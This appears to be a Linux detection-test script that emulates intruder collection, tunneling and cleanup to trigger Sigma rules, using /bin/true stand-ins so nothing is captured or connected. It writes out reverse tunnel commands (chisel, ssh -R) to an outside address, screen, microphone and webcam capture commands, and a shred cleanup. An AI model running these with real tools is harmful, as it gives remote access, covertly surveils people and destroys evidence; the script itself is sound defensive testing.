#!/usr/bin/env bash
# Collection, tunneling and cleanup scenario: what an intruder does once on a host, after the
# foothold. It reads the password policy (T1201), captures the screen (T1113), records the
# microphone (T1123) and the webcam (T1125), opens tunnels for a remote operator (T1572), and
# overwrites a dropped file before deleting it (T1070.004). The Sigma rules of
# rules/sigma/linux (password_policy_discovery, screen_capture, audio_capture, video_capture,
# tunnel_tool, ssh_tunnel_no_shell, secure_file_deletion) fire on these command lines.
#
# The capture and tunnel programs are stand-ins: copies of /bin/true named import, arecord,
# ffmpeg, chisel and ssh, in a hidden work directory under the home directory (not /tmp, whose
# exec rule would fire too). The rules read the image path and the command line only, so a
# stand-in is the stimulus the real program would be. The policy read (cat) and the overwrite
# (shred) are the real programs, on the system's own login.defs and on a throwaway file.
#
# Safety: /bin/true ignores its arguments, so nothing is captured and no connection is made;
# cat only reads; shred overwrites and removes a file the scenario wrote in its work directory.
#
# Seven alerts: one per command line.
#
# Usage:
#   1) terminal A: sudo target/release/agent run
#   2) terminal B: ./scenarios/linux/sigma-collection-tunnel.sh
#   3) expected in terminal A: T1201, T1113, T1123, T1125, T1572 x2 and T1070.004 alerts

set -euo pipefail

. "$(dirname "${BASH_SOURCE[0]}")/../../lib/common.sh"

[ -x /bin/true ] || die_precondition "/bin/true not found"
[ -r /etc/login.defs ] || die_precondition "/etc/login.defs is not readable"
command -v shred >/dev/null || die_precondition "shred not found"
[ -n "${HOME:-}" ] && [ -d "$HOME" ] || die_precondition "HOME is not a directory"

make_workdir WORK "$HOME" .synthaea-scenario-collection-
for tool in import arecord ffmpeg chisel ssh; do
    cp /bin/true "$WORK/$tool"
done

say "Reading the password policy (T1201)..."
cat /etc/login.defs >/dev/null

say "Capturing the screen, the microphone and the webcam through stand-ins (T1113, T1123, T1125)..."
"$WORK/import" -window root "$WORK/screen.png" </dev/null >/dev/null 2>&1 || true
"$WORK/arecord" -f cd -d 5 "$WORK/room.wav" </dev/null >/dev/null 2>&1 || true
"$WORK/ffmpeg" -f v4l2 -i /dev/video0 -frames:v 1 "$WORK/cam.jpg" </dev/null >/dev/null 2>&1 || true

say "Opening two tunnels through stand-ins (T1572)..."
"$WORK/chisel" client 203.0.113.7:8080 R:socks </dev/null >/dev/null 2>&1 || true
"$WORK/ssh" -N -R 9000:127.0.0.1:22 tunnel@203.0.113.7 </dev/null >/dev/null 2>&1 || true

say "Overwriting and deleting a dropped file (T1070.004)..."
printf 'collected output\n' >"$WORK/loot.txt"
shred -u "$WORK/loot.txt"

done_msg "T1201, T1113, T1123, T1125, T1572 x2 and T1070.004 alerts"
